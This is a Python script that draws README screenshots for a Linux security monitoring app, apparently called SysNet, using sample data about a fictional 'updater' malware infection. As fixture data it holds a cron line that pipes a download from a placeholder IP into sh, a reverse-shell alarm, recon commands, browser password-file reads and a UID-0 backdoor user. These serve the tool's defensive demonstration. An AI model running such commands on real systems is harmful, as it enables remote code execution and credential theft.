"""Draws the README pictures in every language, with sample data only.

Usage: QT_QPA_PLATFORM=offscreen python assets/screenshot.py
"""
import math
import sys
import tempfile
import random
import time
from collections import namedtuple
from datetime import datetime, timedelta
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))
from PySide6.QtCore import QSettings, Qt
from PySide6.QtGui import QPainter, QPixmap
from PySide6.QtWidgets import QApplication, QMenu, QSplitter

from sysnet import app as A
from sysnet import boost, doors, eventlog, holders, ioc, traffic, updates
from sysnet.aiwindow import AiWindow
from sysnet.alarmwindow import AlarmWindow
from sysnet.boostwindow import BoostWindow
from sysnet.browserwindow import BrowserWindow
from sysnet.conns import Flow, Snapshot
from sysnet.i18n import LANGUAGES
from sysnet.net import Geo
from sysnet.health import Check
from sysnet.lan import Device
from sysnet.live import DiskNow, Live
from sysnet.sysinfo import Battery, Disk, Look, Process
from sysnet.syswindow import SystemWindow
from sysnet.flowlog import Entry
from sysnet.safetywindow import DetailsWindow, SafetyWindow
from sysnet.watchwindow import WatchWindow
from sysnet.weekwindow import WeekWindow

SITES = {"203.0.113.10": ("Netflix", "ipv4-c012-fra.nflxvideo.net"), "203.0.113.21": ("GitHub", "lb-fra.github.com"),
         "203.0.113.35": ("chatgpt.com", "Cloudflare"), "203.0.113.52": ("Google", "fra16s51-in-f14.1e100.net"),
         "203.0.113.60": ("", ""), "203.0.113.80": ("Cloudflare", ""), "203.0.113.77": ("Fedora", "proxy14.fedoraproject.org")}
RISK = {"203.0.113.60": (9, [("r_lists", 5), ("r_port", 4444)]), "203.0.113.77": (2, [("r_plain", 80)])}
FLOWS = [Flow("firefox", "TCP", "203.0.113.10", 443, 5.8e6, 41e3), Flow("git", "TCP", "203.0.113.21", 22, 3.1e3, 212e3),
         Flow("firefox", "TCP", "203.0.113.35", 443, 88e3, 2.4e3), Flow("dnf", "TCP", "203.0.113.77", 80, 1.2e3, 310),
         Flow("updater", "TCP", "203.0.113.60", 4444, 240, 1.9e3), Flow("chrome", "UDP", "203.0.113.52", 443, 1.1e6, 38e3)]
for flow, rtt, parts, again in zip(FLOWS, (14, 96, 11, 31, 212, None), (4100, 900, 750, 60, 240, 0), (0, 2, 0, 0, 11, 0)):
    flow.rtt, flow.parts, flow.again = rtt, parts, again
NORD = Flow("nordvpnd", "TCP", "203.0.113.80", 443, 7, 12, 4321, "/usr/sbin/nordvpnd", "root", "/system.slice/nordvpnd.service")
BESIDE = [Flow("", "UDP", "198.51.100.77", 51820, 5.9e6, 260e3, beside="tunnel"),
          Flow("kdeconnectd", "TCP", "192.168.178.31", 1716, 90, 120, beside="lan", user="1000")]
AI = {
    "en": ("The line and the VPN are fine. One program behaves like malware: it reports to a blacklisted address every minute. "
           "Look at that first.", "\"updater\" calls a blacklisted address every minute",
           "The program contacts 203.0.113.60 in Panama once a minute on port 4444 and sends a little data each time. Such a steady "
           "rhythm is called beaconing and is typical of software that waits for commands. It is stored in your cache folder and belongs to "
           "no installed package, while real updates come from the package manager on port 443. Harmless explanation: a tool you "
           "built or downloaded yourself.",
           ["If you do not know it, block 203.0.113.60 in SysNet and disconnect from the network.",
            "Keep a copy of the file for analysis, then remove its autostart entry.",
            "Change important passwords from another device."],
           ["ls -l ~/.cache/updater && sha256sum ~/.cache/updater", "Look up the checksum on virustotal.com."],
           ["Regular contact, unknown owner, bad reputation", "Usual websites", "Code hosting, matches the program", "System updates"]),
    "tr": ("Hattın ve VPN'in iyi durumda. Ancak bir program zararlı yazılım gibi davranıyor: Her dakika kara listedeki bir adrese bağlanıyor. "
           "Önce onu incele.", "\"updater\" her dakika kara listedeki bir adrese bağlanıyor",
           "Program dakikada bir 4444 portu üzerinden Panama'daki 203.0.113.60 adresine bağlanıp az miktarda veri gönderiyor. Bu düzene "
           "beaconing denir ve komut bekleyen yazılımlarda görülür. Dosya önbellek klasöründe duruyor ve kurulu paketlerin hiçbirine ait "
           "değil; gerçek güncellemeler paket yöneticisinden, 443 portu üzerinden gelir. Zararsız bir açıklama da mümkün: Kendi yazdığın ya da "
           "indirdiğin bir araç olabilir.",
           ["Tanımıyorsan 203.0.113.60 adresini SysNet'ten engelle ve ağ bağlantısını kes.",
            "İncelemek için dosyanın bir kopyasını sakla, ardından otomatik başlatma kaydını kaldır.",
            "Önemli şifrelerini başka bir cihazdan değiştir."],
           ["ls -l ~/.cache/updater && sha256sum ~/.cache/updater", "Çıkan sağlama değerini virustotal.com'da ara."],
           ["Düzenli bağlantı, sahibi bilinmiyor, kötü üne sahip", "Olağan siteler", "Kod deposu, programla uyumlu", "Sistem güncellemesi"]),
    "de": ("Leitung und VPN sind in Ordnung. Ein Programm verhält sich wie Schadsoftware: Es meldet sich jede Minute bei einer gesperrten "
           "Adresse. Sieh dir das zuerst an.", "„updater“ ruft jede Minute eine gesperrte Adresse",
           "Das Programm verbindet sich einmal pro Minute über Port 4444 mit 203.0.113.60 in Panama und sendet jedes Mal wenige Daten. "
           "Dieser gleichmäßige Takt heißt Beaconing und ist typisch für Software, die auf Befehle wartet. Die Datei liegt im Cache-Ordner "
           "und gehört zu keinem Paket; echte Updates kommen vom Paketmanager über Port 443. Harmlose Erklärung: ein selbst "
           "gebautes oder heruntergeladenes Werkzeug.",
           ["Kennst du es nicht, blockiere 203.0.113.60 in SysNet und trenne das Netz.",
            "Behalte eine Kopie der Datei zur Analyse und entferne dann den Autostart-Eintrag.",
            "Ändere wichtige Passwörter von einem anderen Gerät aus."],
           ["ls -l ~/.cache/updater && sha256sum ~/.cache/updater", "Such die Prüfsumme auf virustotal.com."],
           ["Regelmäßiger Kontakt, Betreiber unbekannt, schlechter Ruf", "Übliche Websites", "Code-Hosting, passt zum Programm",
            "Systemupdates"]),
    "ru": ("С линией и VPN всё в порядке. Одна программа ведёт себя как вредоносная: каждую минуту обращается к адресу из чёрных списков. "
           "Начните с неё.", "«updater» каждую минуту обращается к адресу из чёрных списков",
           "Программа раз в минуту соединяется с 203.0.113.60 в Панаме через порт 4444 и каждый раз отправляет немного данных. Такой ровный "
           "ритм называется beaconing и характерен для программ, которые ждут команд. Файл лежит в папке кэша и не относится ни к одному "
           "пакету, а настоящие обновления приходят от менеджера пакетов через порт 443. Безобидное объяснение: инструмент, который вы "
           "сами написали или скачали.",
           ["Если вы её не знаете, заблокируйте 203.0.113.60 в SysNet и отключитесь от сети.",
            "Сохраните копию файла для анализа, затем удалите запись автозапуска.",
            "Смените важные пароли с другого устройства."],
           ["ls -l ~/.cache/updater && sha256sum ~/.cache/updater", "Найдите контрольную сумму на virustotal.com."],
           ["Регулярные обращения, владелец неизвестен, плохая репутация", "Обычные сайты", "Хостинг кода, подходит программе",
            "Обновления системы"])}
PAST = {
    "en": ("In the last 7 days most data came from Netflix (4.2 GB) and Fedora updates (740 MB). \"updater\" sent 9.6 MB to Panama "
           "and received almost nothing, for the first time three days ago. The speed drops by half in the evening.",
           "The address is on 5 blacklists and \"updater\" sends data there every minute without a visible reason. After the block the "
           "program cannot reach it any more; if it is a tool of yours, that tool stops working.",
           "Power saving is on and the speed varies a lot. Turning it off keeps the Wi-Fi awake; the battery lasts slightly shorter."),
    "tr": ("Son 7 günde en çok veri Netflix'ten (4,2 GB) ve Fedora güncellemelerinden (740 MB) indirildi. \"updater\" Panama'ya 9,6 MB "
           "gönderdi ama neredeyse hiç veri almadı; ilk kez üç gün önce görüldü. İnternet hızı akşamları yarıya düşüyor.",
           "Adres 5 kara listede geçiyor ve \"updater\" belli bir neden olmadan her dakika oraya veri gönderiyor. Engellersen program bu adrese "
           "ulaşamaz; kendi aracınsa çalışmayı bırakır.",
           "Güç tasarrufu açık ve hız çok değişiyor. Kapatırsan Wi-Fi uykuya geçmez, pil biraz daha çabuk biter."),
    "de": ("In den letzten 7 Tagen kamen die meisten Daten von Netflix (4,2 GB) und Fedora-Updates (740 MB). „updater“ hat 9,6 MB nach "
           "Panama gesendet und fast nichts empfangen, zum ersten Mal vor drei Tagen. Abends halbiert sich das Tempo.",
           "Die Adresse steht auf 5 Sperrlisten, und „updater“ sendet jede Minute ohne erkennbaren Grund Daten dorthin. Nach der Sperre "
           "erreicht das Programm sie nicht mehr; ist es dein eigenes Werkzeug, funktioniert es dann nicht.",
           "Energiesparen ist an und das Tempo schwankt stark. Ohne bleibt das WLAN wach; der Akku hält etwas kürzer."),
    "ru": ("За последние 7 дней больше всего данных пришло от Netflix (4,2 ГБ) и обновлений Fedora (740 МБ). «updater» отправил в Панаму "
           "9,6 МБ и почти ничего не получил, впервые три дня назад. По вечерам скорость падает вдвое.",
           "Адрес есть в 5 чёрных списках, и «updater» каждую минуту без видимой причины отправляет туда данные. После блокировки "
           "программа не сможет к нему обратиться; если это ваш инструмент, он перестанет работать.",
           "Энергосбережение включено, и скорость сильно колеблется. Без него Wi-Fi не засыпает; батареи хватит чуть меньше.")}
# grade, attack, improvements
GRADE = {
    "en": ("The program \"updater\" cost 40 points, seven waiting security updates 8 and the open SSH port 5. Firewall, SELinux and disk encryption are fine.",
           "\"updater\" began three days ago, added itself to the services, read the browser passwords and reports to a blacklisted address every minute. Together these steps look like a password thief. There is no sign that anybody logged in from outside.",
           [("Install the security updates", "Seven are waiting, one of them for OpenSSL.", "security", ["Open Security → Updates.", "Press \"Security only\" and enter your password."]),
            ("Start faster", "NetworkManager-wait-online holds up the start for 6.8 seconds and nothing here needs it.", "speed", ["Open System → Start-up and switch it off."])]),
    "tr": ("\"updater\" programı 40, bekleyen yedi güvenlik güncellemesi 8, açık SSH portu 5 puan düşürdü. Güvenlik duvarı, SELinux ve disk şifreleme iyi durumda.",
           "\"updater\" üç gün önce ortaya çıktı, kendini servislere ekledi, tarayıcı şifrelerini okudu ve her dakika kara listedeki bir adrese bağlanıyor. Bütün bunlar birlikte şifre çalan bir yazılımı düşündürüyor. Dışarıdan giriş yapıldığına dair bir iz yok.",
           [("Güvenlik güncellemelerini kur", "Bekleyen yedi güncelleme var, biri OpenSSL için.", "security", ["Güvenlik → Güncellemeler sayfasını aç.", "\"Yalnızca güvenlik\" düğmesine bas ve şifreni gir."]),
            ("Daha hızlı açılış", "NetworkManager-wait-online açılışı 6,8 saniye geciktiriyor ve bu bilgisayarda gerekli değil.", "speed", ["Sistem → Başlangıç sayfasından kapat."])]),
    "de": ("Das Programm „updater“ kostet 40 Punkte, sieben wartende Sicherheitsupdates 8 und der offene SSH-Port 5. Firewall, SELinux und Verschlüsselung sind in Ordnung.",
           "„updater“ tauchte vor drei Tagen auf, trug sich bei den Diensten ein, las die Browser-Passwörter und meldet sich jede Minute bei einer gesperrten Adresse. Zusammen sieht das nach einem Passwortdieb aus. Nichts deutet darauf hin, dass sich jemand von außen angemeldet hat.",
           [("Sicherheitsupdates installieren", "Sieben warten, eines davon für OpenSSL.", "security", ["Öffne Sicherheit → Updates.", "Drück auf „Nur Sicherheit“ und gib dein Passwort ein."]),
            ("Schneller starten", "NetworkManager-wait-online hält den Start 6,8 Sekunden auf, und hier braucht es niemand.", "speed", ["Öffne System → Start und schalte es ab."])]),
    "ru": ("Программа «updater» стоила 40 баллов, семь ожидающих обновлений безопасности 8, открытый порт SSH 5. Брандмауэр, SELinux и шифрование диска в порядке.",
           "«updater» появился три дня назад, добавил себя в службы, прочитал пароли браузера и каждую минуту обращается к адресу из чёрных списков. Вместе это похоже на похитителя паролей. Признаков входа извне нет.",
           [("Установите обновления безопасности", "Ждут семь, одно из них для OpenSSL.", "security", ["Откройте «Безопасность» → «Обновления».", "Нажмите «Только безопасность» и введите пароль."]),
            ("Ускорьте запуск", "NetworkManager-wait-online задерживает запуск на 6,8 секунды, и здесь он никому не нужен.", "speed", ["Откройте «Система» → «Запуск» и отключите его."])])}
Mem = namedtuple("Mem", "total available percent free")
MOVED = {"firefox": (1.1e6, 3.1e5), "git": (2.6e6, 1.2e5), "updater": (2.1e5, 0)}
PROCS = [Process(4100 + i, n, u, c, int(m * 1e6), t, s, 1.0, mine=u == "anna", read=MOVED.get(n, (0, 0))[0] if u == "anna" else None, write=MOVED.get(n, (0, 0))[1] if u == "anna" else None) for i, (n, u, c, m, t, s) in enumerate(
    [("firefox", "anna", 5.2, 912, 84, "sleeping")] + [("Web Content", "anna", 0.9, 180, 27, "sleeping")] * 11 +
    [("gnome-shell", "anna", 2.8, 402, 31, "sleeping"), ("updater", "anna", 1.6, 38, 3, "running"), ("nordvpnd", "root", 0.4, 96, 22, "sleeping"),
     ("git", "anna", 0.7, 24, 1, "running"), ("pipewire", "anna", 0.3, 19, 3, "sleeping"), ("NetworkManager", "root", 0.1, 21, 4, "sleeping"),
     ("systemd", "root", 0.0, 17, 1, "sleeping")])]


def machine(i: int, processes=None) -> Look:
    cores = [max(2, min(98, 15 + 11 * math.sin(i / 4 + 1.7 * c) + 25 * (c == 3) * (math.sin(i / 9) > .3) + (i * 7 + c * 5) % 9)) for c in range(8)]
    heat = [round(61 + 4 * math.sin(i / 11 + c % 4)) for c in range(8)]
    return Look(sum(cores) / 8, cores, max(heat), heat, 3.4, (2.12, 2.31, 2.40), Mem(16.4e9, 8.9e9, 46.0, 1.2e9), Mem(8.2e9, 7.6e9, 7.0, 7.6e9),
                [Disk("/", 510 * 10**9, 214 * 10**9, 291 * 10**9)], Battery(82, "discharging", 4.4, 9.3, 81.0, 41.3, 51.0, 312), processes, 2640.0,
                Live([DiskNow("nvme0n1", max(0, 9e6 * math.sin(i / 5) + 1.1e7 * (i % 17 < 4) + i * 1.2e5), max(4.6e5, 6e6 * math.cos(i / 7) + 3e6), min(97, 12 + 30 * abs(math.sin(i / 5)) + 20 * (i % 17 < 4)))],
                     max(0, 4 * math.sin(i / 3)), 62 + 20 * math.sin(i / 6)))


OUT = Path(__file__).resolve().parent
NOW = datetime.now().replace(hour=14, minute=32, second=0)
qt = QApplication(sys.argv)
qt.setStyleSheet(A.STYLE)


def grab(widget) -> QPixmap:
    img = QPixmap(2 * widget.width(), 2 * widget.height())
    img.setDevicePixelRatio(2)
    img.fill(Qt.GlobalColor.transparent)
    widget.render(img, A.QPoint(), A.QRect(), A.QWidget.RenderFlag.DrawChildren)
    return img


def numbered(w) -> QPixmap:
    """The open panel with a number at everything that the guide explains"""
    edge, shot = 22, grab(w)
    out = QPixmap(2 * (w.width() + 2 * edge), 2 * (w.height() + edge + 8))
    out.setDevicePixelRatio(2)
    out.fill(Qt.GlobalColor.transparent)
    p = QPainter(out)
    p.setRenderHint(QPainter.RenderHint.Antialiasing)
    p.drawPixmap(edge, edge, shot)
    right = w.width() + edge + 11
    line = lambda n: edge + 36 + 16 * n + 8
    spots = [(edge + w.ip_rect().left() + 40, 11)] + [(edge + r.center().x() + 1, 11) for r in (w.new_rect(), w.ai_rect(), w.menu_rect())]
    spots += [(right, line(1)), (right, line(3)), (11, line(5)), (11, line(6)), (11, line(7.5)), (11, line(10)), (11, line(11)),
              (11, edge + w.wave_rect().center().y())]
    p.setFont(A.ui_font(9.5, True))
    for n, (x, y) in enumerate(spots, 1):
        spot = A.QRectF(x - 7.5, y - 7.5, 15, 15)
        p.setPen(Qt.PenStyle.NoPen)
        p.setBrush(A.QColor("#2563eb"))
        p.drawEllipse(spot)
        p.setPen(Qt.GlobalColor.white)
        p.drawText(spot, Qt.AlignmentFlag.AlignCenter, str(n))
    p.end()
    return out


def watch_pictures(w, end):
    """The watch window and the week, with a day on which something happened"""
    now, entry = time.time(), A.watch.persist.entry
    g = w.watch
    g._clock = lambda: now
    A.forensics.owners_of = lambda paths: {p: "cups" if "cups" in p else "" for p in paths}
    old = {f"autostart|{i}": e for i, e in enumerate([
        entry("autostart", "telegram-desktop", "/usr/bin/telegram-desktop -autostart", "/home/anna/.config/autostart/telegram.desktop"),
        entry("cron", "backup", "15 3 * * * root /usr/local/bin/backup.sh", "/etc/cron.d/backup"), entry("shell", ".bashrc", "", "/home/anna/.bashrc"),
        entry("key", "anna@phone", "ssh-ed25519 …Jq3xv0aR1kPz", "/home/anna/.ssh/authorized_keys"), entry("suid", "sudo", "SUID uid 0 gid 0", "/usr/bin/sudo")])}
    now -= 40 * 86400
    g.take_starts(old)
    g.take_usb({"046d:c52b:": {"name": "Logitech USB Receiver", "id": "046d:c52b", "serial": "", "kinds": ["input", "keyboard"]}})
    receiver = g.plugged()
    now = time.time() - 7300
    g.take_starts({**old, "service|u": entry("service", "updater.service", "/home/anna/.cache/updater --daemon", "/home/anna/.config/systemd/user/updater.service"),
                   "cron|u": entry("cron", "crontab -l", "*/5 * * * * curl -s http://203.0.113.60/a | sh", ""),
                   "service|c": entry("service", "cups.service", "/usr/sbin/cupsd -l", "/etc/systemd/system/cups.service")})
    stick = {"0781:5581:4C53": {"name": "SanDisk Ultra", "id": "0781:5581", "serial": "4C53", "kinds": ["storage"]}}
    duck = {"f000:ff02:": {"name": "USB Input Device", "id": "f000:ff02", "serial": "", "kinds": ["keyboard"]}}
    for minutes, plugged in ((0, receiver | stick), (38, receiver), (70, receiver | duck), (71, receiver)):
        now = time.time() - 6800 + 60 * minutes
        g.take_usb(plugged)
    for minutes, using in ((0, {("camera", "zoom"), ("mic", "zoom")}), (47, set()), (80, {("mic", "obs")}), (83, set()), (110, {("mic", "firefox")})):
        now = time.time() - 6900 + 60 * minutes
        g.take_eyes(using)
    g.known.data["logins"] = 1.0
    L = A.watch.logins.Login
    g.take_logins([L(time.time() - 86400, True, "ssh", "anna", "192.168.178.30")] + [L(time.time() - 5000 + 20 * i, False, "ssh", u, "198.51.100.23") for i, u in enumerate(
        ("root", "admin", "test", "anna", "oracle", "pi"))] + [L(time.time() - 1200, False, "sudo", "anna")])
    w.drives = A.diskhealth.drives()
    x = WatchWindow(w)
    for i, name in enumerate(("autostarts", "camera", "usb", "logins")):
        x.tabs.setCurrentIndex(i)
        x.resize(1000, 480)
        x.ensurePolished()
        QApplication.processEvents()
        grab(x).save(str(OUT / f"{name}{end}.png"))
    x.close()


def guard_pictures(w, end):
    """Alarms, access and the event log of that day"""
    now, g = time.time(), w.watchman
    g.sees_commands = g.sees_files = True
    S, chain = ioc.Sign, "updater ← systemd"
    g.alarms.rows = []
    for minutes, count, s in (
            (190, 1, S("cpu", 2, "updater", "", "", key="cpu", values={"n": A.T.percent(96), "cpu": A.T.percent(71)})),
            (121, 1, S("tool", 1, "nmap", "nmap -sS 192.168.178.0/24", "T1046", "bash ← ptyxis", hand=True)),
            (64, 1, S("cradle", 2, "sh", "sh -c curl -s http://203.0.113.60/a | sh", "T1105", "crond")),
            (41, 1, S("files", 3, "updater", "~/.mozilla/firefox/x1.default/logins.json", "T1555", chain, values={"kind": "passwords"})),
            (22, 1, S("recon", 3, "updater", "whoami · uname -a · ps aux · ip a · cat /etc/passwd", "T1082", "sh ← " + chain)),
            (9, 38, S("beacon", 2, "updater", "203.0.113.60:4444", "T1071", "/home/anna/.cache/updater", values={"seconds": 60, "n": 38})),
            (3, 12, S("port", 3, "updater", "203.0.113.60:4444 TCP", "T1571", "/home/anna/.cache/updater", key="port")),
            (1, 1, S("revshell", 3, "bash", "bash -i", "T1059", "updater ← systemd"))):
        g.alarms._clock = lambda m=minutes: now - 60 * m
        g.alarms.add(s)
        g.alarms.rows[-1]["count"] = count
    for kind, app, exe, path, times, odd, minutes in (
            ("passwords", "firefox", "/usr/lib64/firefox/firefox", "~/.mozilla/firefox/x1.default/logins.json", 14, 0, 5), ("cookies", "firefox", "/usr/lib64/firefox/firefox", "~/.mozilla/firefox/x1.default/cookies.sqlite", 60, 0, 2),
            ("passwords", "updater", "~/.cache/updater", "~/.mozilla/firefox/x1.default/logins.json", 1, 2, 41), ("passwords", "updater", "~/.cache/updater", "~/.mozilla/firefox/x1.default/key4.db", 1, 2, 41),
            ("ssh", "ssh", "/usr/bin/ssh", "~/.ssh/id_ed25519", 9, 0, 17), ("keyring", "gnome-keyring-daemon", "/usr/bin/gnome-keyring-daemon", "~/.local/share/keyrings/login.keyring", 2, 0, 300),
            ("shadow", "sudo", "/usr/bin/sudo", "/etc/shadow", 4, 0, 30)):
        g.access.data.append({"at": now - 60 * minutes, "last": now - 60 * minutes, "count": times, "kind": kind, "path": path, "app": app, "exe": exe, "script": "", "odd": odd})
    for e in w.programs.data["seen"].values():
        e["first"] -= 8 * 3600
    E = eventlog.Event
    events = [E(now - 60 * m, level, source, text) for m, level, source, text in (
        (4, 4, "sudo", "anna : TTY=pts/0 ; PWD=/home/anna ; USER=root ; COMMAND=/usr/bin/dnf upgrade"), (12, 3, "sshd-session", "Failed password for root from 198.51.100.23 port 51122 ssh2"),
        (12.3, 3, "sshd-session", "Failed password for invalid user admin from 198.51.100.23 port 51098 ssh2"), (47, 2, "systemd", "ModemManager.service: Failed with result 'exit-code'."),
        (66, 3, "kernel", "nvidia: loading out-of-tree module taints kernel."), (80, 4, "useradd", "new user: name=svc-update, UID=0, GID=0, home=/var/lib/u, shell=/bin/bash"),
        (95, 2, "systemd-coredump", "Process 5120 (gnome-shell) of user 1000 dumped core."), (130, 3, "kernel", "wlp0s20f3: deauthenticated from a8:00:00:00:00:01 (Reason: 15)"),
        (170, 1, "kernel", "Out of memory: Killed process 8812 (java) total-vm:9124416kB"), (240, 3, "setroubleshoot", "SELinux is preventing updater from read access on the file shadow."))]
    eventlog.security = eventlog.read = lambda *a: events
    eventlog.allowed = lambda: True
    x = AlarmWindow(w)
    x._tick.stop()
    for i, name in enumerate(("alarms", "access", "events")):
        x.tabs.setCurrentIndex(i)
        if i == 2:
            x.log.view.setCurrentIndex(3)
        x.resize(1080, 700)
        page = x.pages[i]
        for _ in range(200):
            qt.processEvents()
            if not getattr(page, "busy", False):
                break
            time.sleep(0.02)
        if i == 1:
            page._rows = None
            page.show_table()
            page.table.selectRow(0)
        if i == 0:
            page.table.selectRow(1)
        if i == 2:
            page.table.selectRow(5)
        qt.processEvents()
        grab(x).save(str(OUT / f"{name}{end}.png"))
    x.close()
    U = updates.Update
    w.waiting = updates.Waiting([U("openssl", "3.5.4-3.fc43", "3.5.4-2.fc43", True, "system"), U("kernel-core", "6.17.9-300.fc43", "6.17.8-300.fc43", True, "system"), U("firefox", "146.0.1-1.fc43", "146.0-2.fc43", True, "system"),
                                 U("curl", "8.15.0-5.fc43", "8.15.0-4.fc43", True, "system"), U("vim-minimal", "9.1.2001-1.fc43", "9.1.1972-1.fc43", False, "system"), U("mesa-dri-drivers", "25.2.9-1.fc43", "25.2.8-1.fc43", False, "system"),
                                 U("GIMP", "3.0.8", "", False, "flatpak", "org.gimp.GIMP")], "", "dnf", "sudo dnf upgrade --refresh", True)
    s = SafetyWindow(w, 3)
    s._tick.stop()
    s.resize(1080, 440)
    s.ensurePolished()
    qt.processEvents()
    grab(s).save(str(OUT / f"updates{end}.png"))
    s.close()


def backup_shots(w: A.Panel, end: str):
    """Backups: the plans, and the dialog that makes one"""
    from sysnet import backup
    from sysnet.backupwindow import BackupWindow, PlanDialog
    now, usb = time.time(), {"uuid": "1234-ABCD", "label": "BACKUP"}
    backup.missing = lambda p: []
    backup.disks = lambda: [{"uuid": "1234-ABCD", "label": "BACKUP", "mount": "/run/media/anna/BACKUP", "free": 612e9, "total": 1000e9}]
    backup.image_news = lambda: {"state": "done"}
    backup.drive_ready = lambda folder: True
    w.plans.data = [backup.tidy({"on": on, "name": A.T["bk_r_" + name].split(" (")[0] if name in ("image", "all", "chosen", "sync") else name, "what": what, "way": way, "place": place, "every": every, "secret": secret, "paths": ["/home/anna/Documents"], "done": now - hours * 3600 if hours else 0,
                                "tried": now, "size": size, "error": error, "detail": "BACKUP 2" if error else "", "began": now, "where": where})
                    for on, name, what, way, place, every, secret, hours, size, error, where in (
                        (True, "image", "image", "single", "here", "weekly", False, 30, 38.4e9, "", {}), (True, "image", "image", "single", "usb", "weekly", False, 29, 38.4e9, "", usb), (True, "all", "all", "smart", "usb", "daily", True, 3, 71.2e9, "", usb),
                        (True, "chosen", "chosen", "smart", "drive", "daily", True, 5, 4.1e9, "", {}), (True, "www", "chosen", "single", "ssh", "weekly", True, 50, 1.2e9, "", {"host": "backup.example.org", "user": "anna"}),
                        (True, "sync", "chosen", "mirror", "usb", "always", False, 200, 9.7e9, "unplugged", {"uuid": "9999-ABCD", "label": "BACKUP 2"}))]
    x = BackupWindow(w)
    x._tick.stop()
    x.resize(1040, 480)
    x.plans.table.selectRow(1)
    qt.processEvents()
    grab(x).save(str(OUT / f"backup{end}.png"))
    x.close()
    from sysnet import snappage
    rows = [{"id": time.strftime("%Y-%m-%d_%H-%M-%S", time.localtime(t)), "at": t, "why": why, "kernel": kernel} for days, why, kernel in (
        (0.1, "update", "6.17.8-300.fc43"), (0.6, "auto", "6.17.8-300.fc43"), (1.6, "auto", "6.17.8-300.fc43"), (2.6, "auto", "6.17.7-300.fc43"), (8.6, "auto", "6.17.7-300.fc43"), (15.6, "auto", "6.17.6-300.fc43"), (33.6, "auto", "6.17.4-300.fc43"), (64.6, "auto", "6.17.1-300.fc43")) for t in (now - days * 86400,)]
    snappage.news = lambda: {"rows": rows, "state": "", "pending": ""}
    A.block.snap_able = lambda: ""
    x = BackupWindow(w, 2)
    x._tick.stop()
    x.resize(1000, 520)
    x.snaps.table.selectRow(2)
    qt.processEvents()
    grab(x).save(str(OUT / f"snapshots{end}.png"))
    x.close()
    d = PlanDialog(w, {**w.plans.data[1], "secret": True}, "")
    d.resize(800, 760)
    d.show()
    qt.processEvents()
    grab(d).save(str(OUT / f"backup-plan{end}.png"))
    d.close()
    d = PlanDialog(w, w.plans.data[4], "abcd-efgh")
    d.resize(800, 800)
    d.show()
    qt.processEvents()
    grab(d).save(f"/tmp/w/ssh{end}.png")
    d.close()


def protection_shots(w: A.Panel, end: str):
    """Virus protection, own rules and hardening"""
    from sysnet import harden, rules
    from sysnet.alarmwindow import AlarmWindow
    from sysnet.protectwindow import ProtectWindow
    from sysnet.safetywindow import SafetyWindow
    now, g = time.time(), w.shield
    engine = type("Engine", (), {"name": "ClamAV", "tool": "/usr/bin/clamscan", "ready": lambda s: True, "signatures": lambda s: now - 7200})()
    g.engine, g.downloads = engine, "/home/anna/Downloads"
    g.known.names = dict.fromkeys(map(str, range(3076)), "x")
    w.vt_key = "x"
    sha = "7d1f0a53c2b94e88a6f1d3c5b7e9021f4a6c8e0d2b4f6a8c0e1d3f5b7a9c2e4d"
    g.cases.rows = []
    for minutes, name, source, size, state, verdict, form, why, engine_said, vt, step in (
            (3900, "holiday.zip", "download", 48_300_000, "released", "fine", "ZIP", [], "clean", "0/64", ""),
            (1500, "obs-studio.flatpakref", "download", 4200, "released", "fine", "", [], "clean", "unknown", ""),
            (320, "updater", "started", 8_400_000, "locked", "bad", "Linux program", [["engine", "ClamAV: Unix.Trojan.Generic"], ["vt", "41/66 trojan.generic"], ["packer", "UPX"]], "Unix.Trojan.Generic", "41/66", ""),
            (64, "LibreOffice_26.2_Linux.tar.gz", "download", 214_000_000, "released", "fine", "gzip", [], "clean", "0/61", ""),
            (12, "invoice_2026-12.pdf.exe", "download", 912_000, "ask", "odd", "Windows program", [["vt", "3/71"], ["double", "pdf.exe"], ["inject", "WriteProcessMemory, CreateRemoteThread, VirtualAllocEx"], ["packed", ".text"], ["unsigned", ""]], "clean", "3/71", ""),
            (0.4, "setup-tool.AppImage", "download", 96_200_000, "checking", "", "", [], "", "", "vt_send")):
        r = g.cases.add(f"/home/anna/Downloads/{name}" if source == "download" else f"/home/anna/.cache/{name}", source, "/x" if state in ("checking", "ask") else "", size)
        r.update(at=now - 60 * minutes, state=state, verdict=verdict, form=form, why=why, engine=engine_said, vt=vt, step=step, sha256=sha, sent=step == "vt_send")
    g.cases.counts = {"files": 2318, "bad": 1}
    g.cases.times = {"quick": now - 2 * 86400, "full": now - 20 * 86400}
    g.vault.listed = lambda: [{"id": "1", "at": now - 60 * 320, "name": "updater", "path": "/home/anna/.cache/updater", "size": 8_400_000, "why": "engine ClamAV: Unix.Trojan.Generic", "sha256": sha, "mode": 0o755}]
    x = ProtectWindow(w)
    x._tick.stop()
    x.resize(1000, 720)
    x.files.table.selectRow(1)
    qt.processEvents()
    grab(x).save(str(OUT / f"protection{end}.png"))
    from sysnet import box
    r = g.cases.add("/home/anna/Downloads/video-codec-installer.sh", "download", "/x", 18_400)
    seen = box.judge_lines([["shell", "update.video-codecs.example:4444"], ["steal", "Firefox, SSH"], ["start", "/home/user/.bashrc, /home/user/.config/autostart/codec.desktop"], ["fetch", ""], ["call", "cdn.video-codecs.example:443 ×2"],
                            ["new", "/home/user/.cache/.codec (214 B) ▶"], ["new", "/home/user/.config/autostart/codec.desktop (96 B)"], ["changed", "/home/user/.bashrc"], ["runs", "bash -i"]])
    r.update(at=now - 90, state="ask", verdict="odd", form="bash", why=[*seen.reasons()[:4]], engine="clean", vt="0/62", sha256=sha, box={**seen.as_dict(), "seconds": 6.0})
    x.files.refresh()
    x.files.table.selectRow(0)
    x.findChild(QSplitter).setSizes([150, 520])
    x.resize(1000, 860)
    qt.processEvents()
    grab(x).save(str(OUT / f"sandbox{end}.png"))
    x.tabs.setCurrentIndex(3)
    box.missing = lambda: []
    x.choice.works = ""
    g.options["box"] = True
    x.choice.ticks["box"].blockSignals(True)
    x.choice.ticks["box"].setChecked(True)
    x.choice.refresh()
    x.resize(1000, 900)
    qt.processEvents()
    qt.processEvents()
    grab(x).save(str(OUT / f"protection-settings{end}.png"))
    x.close()
    w.rules.data = []
    for key, on, hits, more in (("user", True, 1, {}), ("admin", True, 0, {}), ("login3", True, 2, {"act": "block"}), ("tool", True, 4, {"act": "stop"}), ("country", False, 0, {}), ("folder", True, 0, {"text": "/etc/ssh"}), ("cpu", True, 1, {})):
        w.rules.data.append(rules.tidy({**dict(rules.TEMPLATES)[key], "name": A.T["r_t_" + key], "on": on, "hits": hits, "last": now - 5000 if hits else 0, **more}))
